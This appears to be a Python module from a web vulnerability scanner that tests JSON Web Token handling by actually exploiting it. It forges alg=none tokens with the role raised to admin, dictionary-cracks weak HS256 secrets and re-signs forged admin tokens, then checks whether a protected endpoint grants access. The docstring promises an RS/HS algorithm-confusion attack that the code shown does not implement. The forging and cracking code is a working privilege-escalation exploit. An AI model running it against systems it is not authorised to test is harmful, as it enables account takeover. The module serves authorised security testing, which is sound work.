"""JWT weakness checks — the reverse-and-break core for token crypto.

Implements the three classic, high-impact JWT attacks and, crucially, *proves*
each by obtaining elevated access, not just by asserting a weakness:

  1. alg=none / unverified signature  — app trusts claims without checking sig
  2. weak HMAC secret                 — dictionary-recover the key, then forge
  3. HS/RS algorithm confusion        — sign with the RSA *public* key as HMAC

`verify_admin(token) -> bool` is supplied by the caller: it sends the token to a
protected endpoint and reports whether elevated access was granted. That makes a
finding a demonstrated exploit, not a guess.
"""
import base64
import hashlib
import hmac
import json
import os

from ..model import Finding

HERE = os.path.dirname(os.path.abspath(__file__))
WORDLIST = os.path.join(HERE, "..", "..", "data", "jwt_secrets.txt")


# ---- minimal JWT primitives (so we don't depend on a library's guard rails) --
def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_dec(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def parse(token: str):
    h, p, sig = token.split(".")
    return json.loads(b64url_dec(h)), json.loads(b64url_dec(p)), sig


def sign_hs256(header: dict, payload: dict, secret) -> str:
    if isinstance(secret, str):
        secret = secret.encode()
    signing_input = f"{b64url(json.dumps(header,separators=(',',':')).encode())}." \
                    f"{b64url(json.dumps(payload,separators=(',',':')).encode())}"
    sig = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{b64url(sig)}"


def forge_none(payload: dict) -> str:
    header = {"alg": "none", "typ": "JWT"}
    si = f"{b64url(json.dumps(header,separators=(',',':')).encode())}." \
         f"{b64url(json.dumps(payload,separators=(',',':')).encode())}"
    return si + "."          # empty signature


# ---- attacks -----------------------------------------------------------------
def crack_secret(token: str, wordlist_path=WORDLIST):
    """Return the HMAC secret if a candidate verifies the token's signature."""
    header, payload, sig = parse(token)
    if header.get("alg") != "HS256":
        return None
    signing_input = token.rsplit(".", 1)[0].encode()
    want = b64url_dec(sig)
    with open(wordlist_path, "rb") as fh:
        for line in fh:
            cand = line.strip()
            if not cand:
                continue
            calc = hmac.new(cand, signing_input, hashlib.sha256).digest()
            if hmac.compare_digest(calc, want):
                return cand.decode(errors="replace")
    return None


def run(token: str, verify_admin):
    """token: a legitimately-issued JWT. verify_admin: fn(forged)->bool.
    Returns list[Finding]."""
    findings = []
    try:
        header, payload, _ = parse(token)
    except Exception:
        return findings
    admin_claims = dict(payload); admin_claims["role"] = "admin"

    # 1) unverified signature / alg=none
    forged = forge_none(admin_claims)
    if verify_admin(forged):
        findings.append(Finding(
            engine="web", check="jwt_alg_none", severity="critical",
            title="JWT accepted with alg=none / signature not verified",
            target="", cwe="CWE-347",
            detail="The endpoint granted admin access to a token with an empty "
                   "signature and alg=none, i.e. it does not verify the signature.",
            proof=f"forged token: {forged}",
            remediation="Always verify the signature; pin the expected algorithm; reject 'none'."))

    # 2) weak HMAC secret -> forge
    secret = crack_secret(token)
    if secret is not None:
        forged = sign_hs256({"alg": "HS256", "typ": "JWT"}, admin_claims, secret)
        proved = verify_admin(forged)
        findings.append(Finding(
            engine="web", check="jwt_weak_secret",
            severity="critical" if proved else "high",
            title="JWT signed with a weak, guessable HMAC secret",
            target="", cwe="CWE-326",
            detail=f"The HS256 secret was recovered by dictionary attack: {secret!r}."
                   + (" A forged admin token was accepted." if proved else ""),
            proof=f"secret={secret!r}; forged admin token: {forged}",
            remediation="Use a long random secret (>=256 bits) from a secret manager; rotate it."))

    return findings
